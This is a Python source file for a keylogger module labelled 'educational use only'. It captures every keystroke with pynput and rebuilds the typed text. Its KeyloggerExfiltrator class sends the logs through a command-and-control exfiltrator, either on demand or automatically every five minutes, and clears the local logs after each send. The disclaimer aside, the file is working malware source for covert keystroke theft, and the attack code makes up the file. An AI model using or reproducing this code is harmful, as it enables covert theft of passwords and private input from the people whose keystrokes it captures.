"""
Keylogger module
Captures keyboard input

⚠️ EDUCATIONAL USE ONLY - Authorized environments only
This demonstrates keylogging techniques for defensive security training
"""
import threading
import time
from datetime import datetime
from pathlib import Path
import sys

_project_root = str(Path(__file__).parent.parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

try:
    from pynput import keyboard
    KEYLOGGER_AVAILABLE = True
except ImportError:
    KEYLOGGER_AVAILABLE = False
    print("[!] Warning: pynput not installed")
    print("[!] Install with: pip install pynput")


class Keylogger:
    """Keyboard event logger"""

    def __init__(self, callback=None):
        """
        Initialize keylogger
        callback: Optional function to call with logged keys
        """
        if not KEYLOGGER_AVAILABLE:
            raise ImportError("pynput library required for keylogging")

        self.keys = []
        self.callback = callback
        self.listener = None
        self.running = False
        self.start_time = None

    def on_press(self, key):
        """Callback for key press events"""
        try:
            # Get key character
            if hasattr(key, 'char'):
                key_char = key.char
            else:
                # Special keys
                key_char = f'[{key.name}]'

            # Log with timestamp
            entry = {
                'timestamp': datetime.now().isoformat(),
                'key': key_char,
                'type': 'press'
            }

            self.keys.append(entry)

            # Call custom callback if provided
            if self.callback:
                self.callback(entry)

        except Exception as e:
            print(f"[!] Key press error: {e}")

    def start(self):
        """Start keylogger"""
        if self.running:
            print("[!] Keylogger already running")
            return

        print("[+] Starting keylogger...")
        self.running = True
        self.start_time = datetime.now()

        # Start keyboard listener
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()

        print("[+] Keylogger active")

    def stop(self):
        """Stop keylogger"""
        if not self.running:
            return

        print("[*] Stopping keylogger...")
        self.running = False

        if self.listener:
            self.listener.stop()

        print("[+] Keylogger stopped")

    def get_log(self) -> str:
        """Get formatted log"""
        if not self.keys:
            return ""

        log_lines = [
            f"=== Keylog ({len(self.keys)} events) ===",
            f"Started: {self.start_time.isoformat() if self.start_time else 'N/A'}",
            f"Ended: {datetime.now().isoformat()}",
            ""
        ]

        # Group keys by time windows (reduce noise)
        current_line = ""
        last_time = None

        for entry in self.keys:
            key = entry['key']
            timestamp = datetime.fromisoformat(entry['timestamp'])

            # Start new line if more than 2 seconds gap
            if last_time and (timestamp - last_time).seconds > 2:
                if current_line:
                    log_lines.append(f"[{last_time.strftime('%H:%M:%S')}] {current_line}")
                current_line = ""

            # Handle special keys
            if key.startswith('[') and key.endswith(']'):
                if key == '[space]':
                    current_line += ' '
                elif key == '[enter]':
                    if current_line:
                        log_lines.append(f"[{timestamp.strftime('%H:%M:%S')}] {current_line}")
                    current_line = ""
                elif key == '[backspace]':
                    current_line = current_line[:-1] if current_line else ""
                else:
                    current_line += key
            else:
                current_line += key if key else ''

            last_time = timestamp

        # Add remaining line
        if current_line:
            log_lines.append(f"[{last_time.strftime('%H:%M:%S')}] {current_line}")

        return '\n'.join(log_lines)

    def clear_log(self):
        """Clear logged keys"""
        self.keys = []

    def save_log(self, file_path: str):
        """Save log to file"""
        log_content = self.get_log()
        with open(file_path, 'w') as f:
            f.write(log_content)
        print(f"[+] Log saved to {file_path}")


class KeyloggerExfiltrator:
    """Integrates keylogger with C2 exfiltration"""

    def __init__(self, exfiltrator):
        """
        Initialize with exfiltrator instance
        exfiltrator: Instance of FileExfiltrator
        """
        self.keylogger = Keylogger()
        self.exfiltrator = exfiltrator
        self.auto_exfil_thread = None

    def start_logging(self, duration: int = None):
        """
        Start keylogging
        duration: Optional duration in seconds
        """
        self.keylogger.start()

        if duration:
            print(f"[*] Will log for {duration} seconds...")
            threading.Timer(duration, self.stop_and_exfil).start()

    def stop_and_exfil(self) -> str:
        """
        Stop logging and exfiltrate log
        Returns: session_id
        """
        self.keylogger.stop()

        # Get log
        log_content = self.keylogger.get_log()

        if not log_content:
            print("[!] No keys logged")
            return None

        print(f"[+] Captured {len(self.keylogger.keys)} keystrokes")

        # Exfiltrate as text
        from common.config import DATA_TYPES
        session_id = self.exfiltrator.exfiltrate_text(
            log_content,
            data_type=DATA_TYPES.get('KEYLOG', 'keylog')
        )

        print(f"[+] Exfiltrated keylog: {session_id}")

        # Clear local log
        self.keylogger.clear_log()

        return session_id

    def auto_exfil(self, interval: int = 300):
        """
        Automatically exfiltrate logs at intervals
        interval: Seconds between exfiltrations (default 5 min)
        """
        def exfil_loop():
            while self.keylogger.running:
                time.sleep(interval)

                if len(self.keylogger.keys) > 0:
                    try:
                        # Get current log without stopping
                        log_content = self.keylogger.get_log()

                        # Exfiltrate
                        from common.config import DATA_TYPES
                        session_id = self.exfiltrator.exfiltrate_text(
                            log_content,
                            data_type=DATA_TYPES.get('KEYLOG', 'keylog')
                        )

                        print(f"[+] Auto-exfiltrated keylog: {session_id}")

                        # Clear log after successful exfil
                        self.keylogger.clear_log()

                    except Exception as e:
                        print(f"[!] Auto-exfil failed: {e}")

        self.auto_exfil_thread = threading.Thread(target=exfil_loop, daemon=True)
        self.auto_exfil_thread.start()


# Example usage
if __name__ == '__main__':
    if not KEYLOGGER_AVAILABLE:
        print("[!] Install pynput: pip install pynput")
        sys.exit(1)

    print("=== Keylogger Demo ===")
    print("⚠️  EDUCATIONAL USE ONLY - Authorized environments only\n")

    # Create keylogger with callback
    def print_key(entry):
        key = entry['key']
        if not (key.startswith('[') and key.endswith(']')):
            print(key, end='', flush=True)

    logger = Keylogger(callback=print_key)

    print("[*] Keylogger will run for 10 seconds...")
    print("[*] Type something to test...\n")

    # Start logging
    logger.start()

    # Run for 10 seconds
    time.sleep(10)

    # Stop
    logger.stop()

    # Get and display log
    print("\n\n" + "="*50)
    print(logger.get_log())
    print("="*50)

    print(f"\n[+] Captured {len(logger.keys)} keystrokes")
